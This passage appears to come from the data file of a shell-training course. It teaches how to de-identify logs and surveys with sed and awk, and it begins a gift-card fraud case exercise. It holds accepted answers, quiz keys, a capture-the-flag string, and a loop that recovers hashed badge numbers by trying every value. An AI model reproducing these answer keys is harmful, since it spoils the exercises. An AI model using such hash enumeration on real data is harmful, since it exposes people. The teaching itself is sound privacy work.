one?",type:"answer_submitted",prompt:"Password",accept:["Sail-Away-77"],see:{t:"What is in your logs?",id:"s-what-is-in-your-logs"},near:[{k:"ans",v:"Sail-Away-77&next=/",html:"The <code>&amp;</code> begins the next part of the address. The password ends before it."}],hints:["Search for the word password.","<code>grep password app.log</code> shows one line. The value stands behind the equals sign.","The password is <strong>Sail-Away-77</strong>. It ends before the <code>&amp;</code>."],learnHtml:"An old form sent the password in the address of the page. So it landed in the log, in the history of the browser, and perhaps in ten other places. Search for the usual words: password, passwd, token, key, secret.",answer:{v:"Sail-Away-77"},titleHtml:"Something worse is in there too: a password, in one single line. Which one?"},{id:"email",title:"Write `~/share/app.log`, in which every mail address is replaced by `<email>`. The number of lines stays the same",type:"simulated_state",condition:"lines(/home/learner/share/app.log, 161) && has(/home/learner/share/app.log, /user=<email>/) && !has(/home/learner/share/app.log, /@/)",see:{t:"A file with rules",id:"s-a-file-with-rules"},near:[{k:"if",cond:"exists(/home/learner/share/app.log) && has(/home/learner/share/app.log, /<email>@|\\S<email>/) && has(/home/learner/share/app.log, /@/)",html:"A part of the addresses is left. Which characters are missing in your pattern?"},{k:"if",cond:"lines(/home/learner/share/app.log, 161) && has(/home/learner/share/app.log, /@/)",html:"There are still mail addresses in it. Did you use <code>-E</code>?"},{k:"if",cond:"exists(/home/learner/share/app.log) && !lines(/home/learner/share/app.log, 161)",html:"Lines are missing. Replace the addresses, do not delete the lines."}],hints:["The rule is <code>s/PATTERN/&lt;email&gt;/g</code>, with the pattern that you know from grep.","Write it into <code>~/mask.sed</code>. Then <code>sed -E -f ~/mask.sed app.log &gt; ~/share/app.log</code>.","<code>echo &#39;s/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+/&lt;email&gt;/g&#39; &gt; ~/mask.sed</code>, and then the sed command."],learnHtml:"Begin a file with rules, <code>~/mask.sed</code>. You always run it on the original, and the result goes into the folder that will be sent. So you can add a rule at any time and run it again.",answer:{cmds:["echo 's/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+/<email>/g' > ~/mask.sed","sed -E -f ~/mask.sed app.log > ~/share/app.log"]},titleHtml:"Write <code>~/share/app.log</code>, in which every mail address is replaced by <code>&lt;email&gt;</code>. The number of lines stays the same"},{id:"token",title:"In `~/share/app.log`, the values of `password=` and `token=` must be `***`. The rest of the address stays",detail:"Collect your rules in a file, `~/mask.sed`, and run all of them again on the original.",type:"simulated_state",condition:"lines(/home/learner/share/app.log, 161) && has(/home/learner/share/app.log, /track\\?c=HLXU\\d+&token=\\*\\*\\*/) && has(/home/learner/share/app.log, /password=\\*\\*\\*&next=/) && !has(/home/learner/share/app.log, /token=[0-9a-f]|Sail/) && !has(/home/learner/share/app.log, /@/)",see:{t:"A file with rules",id:"s-a-file-with-rules"},near:[{k:"if",cond:"has(/home/learner/share/app.log, /password=\\*\\*\\*/) && !has(/home/learner/share/app.log, /&next=/)",html:"You removed too much. The value ends before the <code>&amp;</code>: <code>[^&amp; ]+</code>."},{k:"if",cond:"has(/home/learner/share/app.log, /token=\\*\\*\\*/) && has(/home/learner/share/app.log, /@/)",html:"The tokens are hidden, but the mail addresses are back. Run all rules together on the original."},{k:"if",cond:"has(/home/learner/mask.sed, /token/) && has(/home/learner/share/app.log, /token=[0-9a-f]/)",html:"The rule is in the file. Now run the sed command again."}],hints:["The value goes on until an <code>&amp;</code> or a space: <code>[^&amp; ]+</code>.","<code>s/((token|password)=)[^&amp; ]+/\\1***/g</code>","Add the line to <code>~/mask.sed</code>: <code>echo &#39;s/((token|password)=)[^&amp; ]+/\\1***/g&#39; &gt;&gt; ~/mask.sed</code>. Then run the sed command again."],learnHtml:"Whoever has a valid token is this user, without a password. The support needs to see that there was a token, but not which one. Group 1 keeps the name, and everything up to the next <code>&amp;</code> or space disappears.",answer:{cmds:["echo 's/((token|password)=)[^& ]+/\\1***/g' >> ~/mask.sed","sed -E -f ~/mask.sed app.log > ~/share/app.log"]},titleHtml:"In <code>~/share/app.log</code>, the values of <code>password=</code> and <code>token=</code> must be <code>***</code>. The rest of the address stays",detailHtml:"Collect your rules in a file, <code>~/mask.sed</code>, and run all of them again on the original."},{id:"card",title:"Only the last four digits of each card number may remain, with `****` in front of them",type:"simulated_state",condition:"has(/home/learner/share/app.log, /card=\\*{4,12}4444\\b/) && has(/home/learner/share/app.log, /card=\\*{4,12}0005\\b/) && !has(/home/learner/share/app.log, /card=[^\\n ]*\\d{5}/) && !has(/home/learner/share/app.log, /@|token=[0-9a-f]/)",see:{t:"A file with rules",id:"s-a-file-with-rules"},near:[{k:"if",cond:"has(/home/learner/share/app.log, /card=\\*+[ \\n]/)",html:"Now the last four digits are gone too. Keep them in a second group."},{k:"if",cond:"has(/home/learner/mask.sed, /card/) && has(/home/learner/share/app.log, /card=\\d{5}/)",html:"The rule is in the file. Now run the sed command again."}],hints:["Keep <code>card=</code> as group 1 and the last four digits as group 2.","<code>s/(card=)[0-9]+([0-9]{4})/\\1****\\2/</code>","<code>echo &#39;s/(card=)[0-9]+([0-9]{4})/\\1****\\2/&#39; &gt;&gt; ~/mask.sed</code>, and run the sed command again."],learnHtml:"The last four digits help a customer to recognise the card, and they are useless for a thief. More should never have been in this log at all: the rules of the card companies forbid it. That is another sentence for your report.",answer:{cmds:["echo 's/(card=)[0-9]+([0-9]{4})/\\1****\\2/' >> ~/mask.sed","sed -E -f ~/mask.sed app.log > ~/share/app.log"]},titleHtml:"Only the last four digits of each card number may remain, with <code>****</code> in front of them"},{id:"ip",title:"Round the addresses: `192.0.2.41` becomes `192.0.2.0`. And hide the phone numbers completely",type:"simulated_state",condition:"lines(/home/learner/share/app.log, 161) && has(/home/learner/share/app.log, /ip=192\\.0\\.2\\.0\\b/) && !has(/home/learner/share/app.log, /ip=\\d+\\.\\d+\\.\\d+\\.[1-9]/) && !has(/home/learner/share/app.log, /\\+\\d|555/) && has(/home/learner/share/app.log, /4 of 4 in use/) && !has(/home/learner/share/app.log, /@|token=[0-9a-f]|card=[^\\n ]*\\d{5}/)",see:{t:"A file with rules",id:"s-a-file-with-rules"},near:[{k:"if",cond:'has(/home/learner/share/app.log, /ip=192\\.0\\.2\\.0/) && has(/home/learner/share/app.log, /phone="\\+/)',html:"The addresses are round. Now the phone numbers."},{k:"if",cond:'has(/home/learner/share/app.log, /phone="\\*/) && has(/home/learner/share/app.log, /ip=\\d+\\.\\d+\\.\\d+\\.[1-9]/)',html:"The phone numbers are hidden. Now the last number of the addresses."}],hints:["The first three numbers with their dots are group 1. Behind it comes a 0.","<code>s/\\b(([0-9]{1,3}\\.){3})[0-9]{1,3}\\b/\\10/g</code> and <code>s/phone=&quot;[^&quot;]*&quot;/phone=&quot;***&quot;/</code>","Add both lines to <code>~/mask.sed</code> with an editor or with <code>echo</code>, and run the sed command again."],learnHtml:"Rounded to the network, an address still says from which area a request came, but no longer from whom. Phone numbers are of no use to the support, so they go completely. Look at &quot;4 of 4 in use&quot; afterwards: your rules must not damage the error message.",answer:{cmds:["echo 's/\\b(([0-9]{1,3}\\.){3})[0-9]{1,3}\\b/\\10/g' >> ~/mask.sed",`echo 's/phone="[^"]*"/phone="***"/' >> ~/mask.sed`,"sed -E -f ~/mask.sed app.log > ~/share/app.log"]},titleHtml:"Round the addresses: <code>192.0.2.41</code> becomes <code>192.0.2.0</code>. And hide the phone numbers completely"},{id:"users",title:"In `logins.csv`, the support has to see **which events belong together**, but not who it was. Write `~/share/logins.csv` with `user-01`, `user-02` and so on, the same name always with the same number, in the order in which the names first appear",detail:"Think about the column `ip` as well: every person has an own address. Make it `10.20.4.0`.",type:"simulated_state",condition:"lines(/home/learner/share/logins.csv, 91) && has(/home/learner/share/logins.csv, /^time,user,ip,result\\n2026-11-17T06:43:22Z,user-01,10\\.20\\.4\\.0,failed\\n2026-11-17T06:46:20Z,user-02,/) && !has(/home/learner/share/logins.csv, /mary|paige|lily|martin|tom|iris|jason/) && !has(/home/learner/share/logins.csv, /10\\.20\\.4\\.[1-9]/) && has(/home/learner/share/logins.csv, /user-07/) && !has(/home/learner/share/logins.csv, /user-08/)",see:{t:"The same name, the same number",id:"s-the-same-name-the-same-number"},near:[{k:"if",cond:"has(/home/learner/share/logins.csv, /user-0\\d,10\\.20\\.4\\.[1-9]/)",html:"The names are hidden, but every person has an own address. Round the third column as well."},{k:"if",cond:"has(/home/learner/share/logins.csv, /user-08/)",html:"There are only seven people. A name must get the same number each time."},{k:"if",cond:"has(/home/learner/share/logins.csv, /^time user/)",html:"The commas are gone. Set the separator for the output: <code>-v OFS=,</code>."}],hints:["An array <code>m</code> keeps the new name for each old one.","<code>!($2 in m) {m[$2] = sprintf(&quot;user-%02d&quot;, ++n)}</code>, and then <code>{$2 = m[$2]; $3 = &quot;10.20.4.0&quot;; print}</code>.","<code>awk -F, -v OFS=, &#39;NR == 1 {print; next} !($2 in m) {m[$2] = sprintf(&quot;user-%02d&quot;, ++n); print m[$2] &quot;,&quot; $2 &gt; &quot;map.csv&quot;} {$2 = m[$2]; $3 = &quot;10.20.4.0&quot;; print}&#39; logins.csv &gt; ~/share/logins.csv</code>"],learnHtml:"The support wants to see that one person failed five times in a row. So the replacement has to be the same each time. awk gives out numbers at the first meeting and remembers them. And the column with the address would give everybody away, so it is rounded too.",answer:{cmds:[`awk -F, -v OFS=, 'NR == 1 {print; next} !($2 in m) {m[$2] = sprintf("user-%02d", ++n); print m[$2] "," $2 > "map.csv"} {$2 = m[$2]; $3 = "10.20.4.0"; print}' logins.csv > ~/share/logins.csv`]},titleHtml:"In <code>logins.csv</code>, the support has to see <strong>which events belong together</strong>, but not who it was. Write <code>~/share/logins.csv</code> with <code>user-01</code>, <code>user-02</code> and so on, the same name always with the same number, in the order in which the names first appear",detailHtml:"Think about the column <code>ip</code> as well: every person has an own address. Make it <code>10.20.4.0</code>."},{id:"map",title:"Keep the list that says who is `user-01`, as `~/map.csv`. Only you may read it",detail:"One line per person: the new name, a comma, the real name.",type:"simulated_state",condition:"lines(/home/learner/map.csv, 7) && has(/home/learner/map.csv, /^user-01,\\w+\\n/) && mode(/home/learner/map.csv, 600)",see:{t:"The same name, the same number",id:"s-the-same-name-the-same-number"},near:[{k:"if",cond:"exists(/home/learner/share/map.csv)",html:"Not into the shared folder! With this list, everything is open again. Move it: <code>mv ~/share/map.csv ~/</code>."},{k:"if",cond:"lines(/home/learner/map.csv, 7) && !mode(/home/learner/map.csv, 600)",html:"The list is right. Now nobody else should read it: <code>chmod 600 ~/map.csv</code>."}],hints:["The awk program can write it on the way: <code>print m[$2] &quot;,&quot; $2 &gt; &quot;map.csv&quot;</code>.","Then set the rights: only you, read and write.","<code>chmod 600 ~/map.csv</code>"],learnHtml:"If the support finds something about user-05, you need to know who that is. This small list is the key to the whole file. It never goes into the shared folder, and only you may read it.",answer:{cmds:["chmod 600 ~/map.csv"]},titleHtml:"Keep the list that says who is <code>user-01</code>, as <code>~/map.csv</code>. Only you may read it",detailHtml:"One line per person: the new name, a comma, the real name."},{id:"hash",title:"Martin thinks that a hash hides everything. Read `badge.txt`. All our badges are between 4400 and 4599. Which one is it?",type:"answer_submitted",prompt:"Badge number",accept:["4431"],see:{t:"Why a hash is not a hiding place",id:"s-why-a-hash-is-not-a-hiding-place"},near:[{k:"cmd",re:"echo \\$n \\| sha256sum",fl:"",html:"<code>echo</code> adds a line end, and then the hash is another one. Use <code>printf %s $n</code>."}],hints:["A loop over all numbers: <code>for n in $(seq 4400 4599)</code>.","In the loop: <code>printf %s $n | sha256sum</code> gives the hash. Compare the first 64 characters with the file.","<code>for n in $(seq 4400 4599); do h=$(printf %s $n | sha256sum | cut -d&#39; &#39; -f1); grep -q $h badge.txt &amp;&amp; echo $n; done</code> prints <strong>4431</strong>."],learnHtml:"Martin is right that nobody can calculate a hash backwards. But you can go forwards: calculate the hash of all 200 badges, and compare. For a computer that is nothing. The badge even turns out to be his own.",answer:{v:"4431"},titleHtml:"Martin thinks that a hash hides everything. Read <code>badge.txt</code>. All our badges are between 4400 and 4599. Which one is it?"},{id:"alone",title:"`survey.csv` has no names. But how many people are the **only one** with their age, department and site?",type:"answer_submitted",prompt:"Number",accept:["27"],see:{t:"Anonymous is harder than it looks",id:"s-anonymous-is-harder-than-it-looks"},near:[{k:"cmd",re:"uniq -u",fl:"",html:"Good idea. Take only the first three columns, with <code>cut -d, -f1-3</code>, and sort before it."}],hints:["Build one name from three columns: <code>$1 &quot;,&quot; $2 &quot;,&quot; $3</code>, and count.","At the end, count the drawers in which the number is 1.","<code>awk -F, &#39;NR &gt; 1 {c[$1 &quot;,&quot; $2 &quot;,&quot; $3]++} END {for (k in c) if (c[k] == 1) n++; print n}&#39; survey.csv</code> prints <strong>27</strong> of 35."],learnHtml:"No names, so everything is fine? Count how many people share the same three values. If there is only one, everybody in this department knows whose answer it is. In this small table, that is nearly everyone.",answer:{v:"27"},titleHtml:"<code>survey.csv</code> has no names. But how many people are the <strong>only one</strong> with their age, department and site?"},{id:"coarse",title:"Write `~/share/survey.csv` with only `age_group`, `department` and `answer`, and ages like `20-29`. Then at least three people share every group",type:"simulated_state",condition:"lines(/home/learner/share/survey.csv, 36) && kanon(/home/learner/share/survey.csv, 3, 1, 2) && has(/home/learner/share/survey.csv, /^age_group,department,answer\\n([234]0-[234]9,(port|yard|office),(happy|neutral|unhappy)\\n)+$/)",see:{t:"Anonymous is harder than it looks",id:"s-anonymous-is-harder-than-it-looks"},near:[{k:"if",cond:"has(/home/learner/share/survey.csv, /north|south/)",html:"The site is still in it, and makes small groups again. Leave it out."},{k:"if",cond:"has(/home/learner/share/survey.csv, /^\\d0-\\d9/)",html:"The first line should be the header: <code>age_group,department,answer</code>."},{k:"if",cond:"has(/home/learner/share/survey.csv, /^age,department/)",html:"The columns have changed, so change the header too: <code>age_group,department,answer</code>."}],hints:["The group of an age: <code>int($1 / 10) * 10</code> gives 20, 30 or 40.","Print <code>d &quot;-&quot; d + 9</code>, then the department and the answer. The header changes too.","<code>awk -F, &#39;NR == 1 {print &quot;age_group,department,answer&quot;; next} {d = int($1 / 10) * 10; print d &quot;-&quot; d + 9 &quot;,&quot; $2 &quot;,&quot; $4}&#39; survey.csv &gt; ~/share/survey.csv</code>"],learnHtml:"Rounding the age and leaving out the site makes the groups bigger. Now nobody is alone, and the survey still answers the question which department is unhappy. The other company never needed more.",answer:{cmds:[`awk -F, 'NR == 1 {print "age_group,department,answer"; next} {d = int($1 / 10) * 10; print d "-" d + 9 "," $2 "," $4}' survey.csv > ~/share/survey.csv`]},titleHtml:"Write <code>~/share/survey.csv</code> with only <code>age_group</code>, <code>department</code> and <code>answer</code>, and ages like <code>20-29</code>. Then at least three people share every group"},{id:"left",title:"Before you send anything: search the whole folder `~/share` once more. One file, written by somebody else, still has a private phone number. Which one?",type:"answer_submitted",prompt:"File name",accept:["case.txt","share/case.txt"],see:{t:"Check before you send",id:"s-check-before-you-send"},near:[{k:"ans",v:"app.log",html:"You have hidden the numbers there. Look at the files that you did not write."},{k:"cmd",re:"^grep (?!.*-\\w*r).*share$",fl:"",html:"For a whole folder, grep needs <code>-r</code>."}],hints:["Search all files in the folder for the beginning of a phone number.","<code>grep -rnE &#39;\\+[0-9]&#39; ~/share</code>","It finds the home number of Lily Bright in <strong>case.txt</strong>. Remove the line before you send anything."],learnHtml:"You have cleaned your own files. But the folder is sent as a whole. So at the end, search the folder, and not your memory. A friendly note from a colleague is the classic mistake.",answer:{v:"case.txt"},titleHtml:"Before you send anything: search the whole folder <code>~/share</code> once more. One file, written by somebody else, still has a private phone number. Which one?"}],flags:[],quiz:[{id:"q1",prompt:"You replace each name by the same number everywhere, and keep the list in a safe. What is that called?",options:["Compression","Anonymisation, so no privacy law applies any more","Encryption, because the list is the key","Pseudonymisation. The data still count as personal"],correct:3,explanation:"Somebody with the list can go back. In the EU, such data are still personal data, with all duties, but the risk is much smaller.",promptHtml:"You replace each name by the same number everywhere, and keep the list in a safe. What is that called?",optionsHtml:["Compression","Anonymisation, so no privacy law applies any more","Encryption, because the list is the key","Pseudonymisation. The data still count as personal"],explHtml:"Somebody with the list can go back. In the EU, such data are still personal data, with all duties, but the risk is much smaller."},{id:"q2",prompt:"Why does the SHA-256 of a phone number not hide it?",options:["There are few possible numbers, so somebody can try all of them","SHA-256 has been broken and can be calculated backwards","Phone numbers begin with a plus sign, which SHA-256 leaves out","The hash is too short for a phone number"],correct:0,explanation:"Nobody has to reverse the hash. A computer calculates the hash of every possible number and compares.",promptHtml:"Why does the SHA-256 of a phone number not hide it?",optionsHtml:["There are few possible numbers, so somebody can try all of them","SHA-256 has been broken and can be calculated backwards","Phone numbers begin with a plus sign, which SHA-256 leaves out","The hash is too short for a phone number"],explHtml:"Nobody has to reverse the hash. A computer calculates the hash of every possible number and compares."},{id:"q3",prompt:"What is the best protection for data that the other company does not need?",options:["Send them as a picture","Do not send them","Send them in a packed file with a long password","Send them, and ask for a signature first"],correct:1,explanation:"This is called data minimisation. What you do not send cannot leak, be lost or be sold.",promptHtml:"What is the best protection for data that the other company does not need?",optionsHtml:["Send them as a picture","Do not send them","Send them in a packed file with a long password","Send them, and ask for a signature first"],explHtml:"This is called data minimisation. What you do not send cannot leak, be lost or be sold."},{id:"q4",prompt:"A password stands in a log that many people have read. You mask it in the copy. What else has to happen?",options:["The log has to be deleted from all servers without a trace","The user should be warned not to type passwords","Nothing, the copy is clean now","Change the password, and stop the program from writing it"],correct:3,explanation:"It counts as known. And as long as the program puts it into addresses, tomorrow's log has the next one.",promptHtml:"A password stands in a log that many people have read. You mask it in the copy. What else has to happen?",optionsHtml:["The log has to be deleted from all servers without a trace","The user should be warned not to type passwords","Nothing, the copy is clean now","Change the password, and stop the program from writing it"],explHtml:"It counts as known. And as long as the program puts it into addresses, tomorrow&#39;s log has the next one."},{id:"q5",prompt:"A survey without names asks for age, department and site. Why can it still point to a person?",options:["It cannot, because without names no data are personal","The combination can be unique, even if each answer alone is common","Because surveys are always stored together with the address of the computer","The answers have a time"],correct:1,explanation:"There are many people aged 47, and many in the office, but perhaps only one who is both. Round the values, or leave columns out.",promptHtml:"A survey without names asks for age, department and site. Why can it still point to a person?",optionsHtml:["It cannot, because without names no data are personal","The combination can be unique, even if each answer alone is common","Because surveys are always stored together with the address of the computer","The answers have a time"],explHtml:"There are many people aged 47, and many in the office, but perhaps only one who is both. Round the values, or leave columns out."}],groups:[{title:"What is in there?",checks:["mails","secret"]},{title:"Rules for the log",checks:["email","token","card","ip"]},{title:"Names and numbers",checks:["users","map","hash"]},{title:"Tables without names",checks:["alone","coarse","left"]}],walk:`<ol>
<li><code>grep -oE &#39;[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+&#39; app.log | sort -u | wc -l</code></li>
<li><code>grep password app.log</code></li>
<li>The rule for mail in <code>~/mask.sed</code>, then <code>sed -E -f ~/mask.sed app.log &gt; ~/share/app.log</code></li>
<li>The rule for tokens, run it again</li>
<li>The rule for cards, run it again</li>
<li>The rules for addresses and phones, run it again</li>
<li>The awk program from this lesson, with <code>&gt; ~/share/logins.csv</code></li>
<li><code>chmod 600 ~/map.csv</code></li>
<li>A loop over all badges, compared with the hash</li>
<li>Count the combinations of <code>survey.csv</code></li>
<li>Groups of ten years, no site</li>
<li><code>grep -rE &#39;\\+[0-9]&#39; ~/share</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Which things in a log point to a person</li>
<li>How to hide them and keep the log useful</li>
<li>How to replace names so that events still belong together</li>
<li>Why &quot;without names&quot; and &quot;hashed&quot; are not the same as anonymous</li>
</ul>
<h2 id="s-what-is-in-your-logs">What is in your logs?</h2>
<p><strong>Personal data</strong> is everything that can point to a person, directly or together with something else. You will find more of it than you think:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>Examples</th>
</tr>
</thead>
<tbody><tr>
<td>Direct</td>
<td>Name, mail address, phone number, photo</td>
</tr>
<tr>
<td>Indirect</td>
<td>IP address, badge number, customer number, licence plate</td>
</tr>
<tr>
<td>Together</td>
<td>Age, department and site</td>
</tr>
<tr>
<td>Not personal, but secret</td>
<td>Passwords, tokens, keys, card numbers</td>
</tr>
</tbody></table></div>
<p>The last row is the worst one. A <strong>token</strong> in a log lets anybody act as this user until it expires. If you find a password in a log, it is not enough to hide it in the copy: it has to be changed, and the program must stop writing it.</p>
<p>Before you share data, ask in this order:</p>
<ol>
<li><strong>Do they need it at all?</strong> What you do not send cannot leak. This is the principle of <strong>data minimisation</strong>.</li>
<li>Can it be shorter: fewer days, fewer columns, only the errors?</li>
<li>What is left: hide, round or replace it.</li>
</ol>
<p>In many countries this is the law. In the European Union it is the GDPR.</p>
<h2 id="s-three-ways-to-hide-a-value">Three ways to hide a value</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Way</th>
<th>Example</th>
<th>The reader still sees</th>
</tr>
</thead>
<tbody><tr>
<td>Mask</td>
<td><code>card=****4444</code>, <code>&lt;email&gt;</code></td>
<td>That there was a value</td>
</tr>
<tr>
<td>Round</td>
<td><code>192.0.2.0</code>, <code>20-29</code></td>
<td>The area, the group</td>
</tr>
<tr>
<td>Replace</td>
<td><code>user-07</code></td>
<td>Which events belong together</td>
</tr>
</tbody></table></div>
<p>Choose by what the reader needs. To find a bug in the memory of a server, nobody needs an address of a customer. To find out why one user is logged out again and again, you need to see that it is always the same one, but not who.</p>
<h2 id="s-a-file-with-rules">A file with rules</h2>
<p>Write your rules into a file, one per line, and run them all in one go: <code>sed -E -f mask.sed app.log &gt; share/app.log</code>. Always start from the <strong>original</strong>. If you find something new, add a rule and run it again.</p>
<pre><code># mask.sed
s/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[a-z]+/&lt;email&gt;/g
s/((token|password)=)[^&amp; ]+/\\1***/g
s/(card=)[0-9]+([0-9]{4})/\\1****\\2/
s/\\b(([0-9]{1,3}\\.){3})[0-9]{1,3}\\b/\\10/g
s/phone=&quot;[^&quot;]*&quot;/phone=&quot;***&quot;/
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Rule</th>
<th>Idea</th>
</tr>
</thead>
<tbody><tr>
<td>Mail</td>
<td>Everything around an <code>@</code> that may be a part of an address</td>
</tr>
<tr>
<td>Token</td>
<td>Group 1 is the name with the equals sign. Then everything up to <code>&amp;</code> or a space</td>
</tr>
<tr>
<td>Card</td>
<td>The first digits disappear, the last four stay. This is what card companies allow you to show</td>
</tr>
<tr>
<td>Address</td>
<td>Group 1 is the first three numbers. <code>\\1</code> and then a <code>0</code></td>
</tr>
</tbody></table></div>
<p><code>\\10</code> looks strange. sed knows only <code>\\1</code> to <code>\\9</code>, so this is group 1 and then a zero.</p>
<p>Test every rule twice: does it catch everything, and does it leave the rest alone? <code>diff original copy | head</code> shows what has changed.</p>
<h2 id="s-the-same-name-the-same-number">The same name, the same number</h2>
<p>A <strong>pseudonym</strong> is a replacement that is always the same for the same person. awk does it with an array: at the first meeting, a name gets the next number, and later it is looked up.</p>
<pre><code>awk -F, -v OFS=, &#39;
    NR == 1 {print; next}
    !($2 in m) {m[$2] = sprintf(&quot;user-%02d&quot;, ++n); print m[$2] &quot;,&quot; $2 &gt; &quot;map.csv&quot;}
    {$2 = m[$2]; $3 = &quot;10.20.4.0&quot;; print}&#39; logins.csv
</code></pre>
<p><code>print ... &gt; &quot;map.csv&quot;</code> inside of awk writes into another file. This list is the key to everything. It stays with you, with <code>chmod 600</code>, or you delete it if nobody will need it.</p>
<p>Watch the other columns. If each person has an own computer, the address is as good as the name.</p>
<h2 id="s-why-a-hash-is-not-a-hiding-place">Why a hash is not a hiding place</h2>
<p>A <strong>hash</strong> such as SHA-256 is a fingerprint of a value: you cannot calculate it backwards. So people think that it hides the value. But nobody has to go backwards. If there are only 200 badges, you calculate 200 fingerprints and compare. There are fewer than ten billion phone numbers, which a normal computer tries within minutes. The same is true for mail addresses, birthdays and licence plates.</p>
<p>A secret value that is mixed in, a <strong>key</strong>, helps: without the key, nobody can calculate the list. The method is called HMAC. But for a small table, plain numbers with a list in the safe are simpler.</p>
<h2 id="s-anonymous-is-harder-than-it-looks">Anonymous is harder than it looks</h2>
<p>In the 1990s, a researcher showed that date of birth, sex and postal code are enough to name most people in the United States. Each of the three is harmless. The <strong>combination</strong> is unique.</p>
<p>Even what people do can give them away. In 2006, AOL published 20 million searches for researchers, with numbers instead of names. Reporters read what number 4417749 had searched for, and found the woman behind it within days.</p>
<p>So count the combinations. In awk, <code>c[$1 &quot;,&quot; $2 &quot;,&quot; $3]++</code> counts how many people share the same three values. If the answer is 1, this person can be found by everybody who knows the department.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Remedy</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>Leave a column out</td>
<td>No site</td>
</tr>
<tr>
<td>Round</td>
<td>Age 34 becomes 30-39</td>
</tr>
<tr>
<td>Join small groups</td>
<td>&quot;IT and office&quot;</td>
</tr>
<tr>
<td>Leave out rare rows</td>
<td>The only director</td>
</tr>
</tbody></table></div>
<p>If every combination stands for at least <em>k</em> people, the table is called <strong>k-anonymous</strong>. Here you will reach k = 3. For health data, that would be far too small. And even then, if all three gave the same answer, you know the answer of each one.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>Pseudonymous</td>
<td>Somebody with the list can go back. Still personal data</td>
</tr>
<tr>
<td>Anonymous</td>
<td>Nobody can go back, not even you. Hard to reach</td>
</tr>
</tbody></table></div>
<h2 id="s-check-before-you-send">Check before you send</h2>
<p>Search the <strong>finished</strong> folder, not the files that you think you have changed:</p>
<pre><code>grep -rnE &#39;@|password|token=[^*]|\\+[0-9]{2} &#39; share/
</code></pre>
<p>Files have more than their content: the name of a file, its owner, and for pictures and documents the author and the place. And ask a second person to look. You know too well what should be in there.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/122/final" target="_blank" rel="noopener noreferrer">NIST SP 800-122: protecting personally identifiable information</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/188/final" target="_blank" rel="noopener noreferrer">NIST SP 800-188: de-identifying government datasets</a></li>
<li><a href="https://en.wikipedia.org/wiki/AOL_search_log_release" target="_blank" rel="noopener noreferrer">The AOL search log release</a></li>
<li><a href="https://dataprivacylab.org/projects/identifiability/" target="_blank" rel="noopener noreferrer">Simple demographics often identify people uniquely, by Latanya Sweeney</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"16-case",title:"Case file: the empty gift cards",summary:"Since this morning, gift cards of the shop are empty, and nobody knows why. You have two days of requests, the orders, a list from the warehouse and angry mails. Find out what happened, stop what can be stopped, and write the report.",track:"core",difficulty:"advanced",estimated_minutes:75,tags:["case","logs","jq","csv","awk","fraud","incident report"],objectives:["Choose the right tool for each kind of file","Find an attack that hides behind many addresses","Join logs and orders and calculate the damage","Share evidence without the data of customers","Write a short report from numbers that you can prove"],standards:{mitre_attack:["T1110","T1090"],nist:["SP 800-61r3","SP 800-86"],cwe:["CWE-799","CWE-307"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["gift"],files:[{path:"/home/learner/case",dir:!0},{path:"/home/learner/share",dir:!0}],apps:["terminal","report","timeline","jsontree","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"Ticket 2741: empty gift cards",body:"From Paige: a dozen mails in one morning, nearly all about empty gift cards. All we have is in ~/evidence. Put your results into ~/case. Some of the parcels may still be in the warehouse, so please be quick.",icon:"report"}},report:{title:"Incident report, ticket 2741",intro:"Numbers from your files in ~/case. Times are in UTC.",fields:[{label:"The device behind the attack",accept:["d-7f3a91c2","7f3a91c2"],wrong:"Which device got most of the 404 answers?"},{label:"Addresses it used",accept:["41"],wrong:"Count each address of the device once."},{label:"Time of its first check",help:"Hours, minutes and seconds, in UTC.",accept:["21:41:01","/^(2026-11-17[t ])?21:41:01z?$/"],wrong:"The first line of your timeline."},{label:"Why did the limit not stop it?",options:["The limit counts each address alone, and none reached 20","The limit was switched off during the night","The device sent no address with its requests"],accept:["The limit counts each address alone, and none reached 20"],wrong:"Compare the README with the highest number of checks per address and hour."},{label:"Damage in euros",accept:["994.5","994.50","994,50","994,5"],wrong:"The sum of the amounts in fraud.csv. Mind the decimal comma."},{label:"One card in the tickets is empty for another reason. Which one?",accept:["HL-ZU7F-YJBA"],wrong:"comm shows what stands only in victims.txt."},{label:"What has to happen in the next ten minutes?",options:["Stop the parcels in the warehouse, and block the cards that still have money","Delete the requests of the device from the log","Block the 41 addresses for good, and close the ticket","Ask the customers to choose longer passwords"],accept:["Stop the parcels in the warehouse, and block the cards that still have money"],wrong:"What can still be saved? You have two lists for it."},{label:"What would stop the next one?",options:["Limit failed checks per device and for the whole shop, and raise an alarm","Allow 10 checks per address and not 20","Write the codes in small letters","Keep the log for one day only"],accept:["Limit failed checks per device and for the whole shop, and raise an alarm"],wrong:"The attacker had 41 addresses and could have had 400. What did not change?"}],success:"The warehouse has taken five parcels off the shelf, and three cards with money are blocked before anybody used them. The customers get a mail before they have to write one. Good text work saves real things.",flag:"SHELLSCHOOL{forty_one_doors_one_device}"},checks:[{id:"ev",title:"Take a checksum of every file in `~/evidence`, and keep the list as `~/case/SHA256SUMS`",detail:"So you can prove later that nothing was changed.",type:"simulated_state",condition:"lines(/home/learner/case/SHA256SUMS, 6) && has(/home/learner/case/SHA256SUMS, /^[0-9a-f]{64} [ *]\\S*api-2026-11-17\\.jsonl\\.gz$/m) && has(/home/learner/case/SHA256SUMS, /^[0-9a-f]{64} [ *]\\S*tickets\\.txt$/m)",see:{t:"A 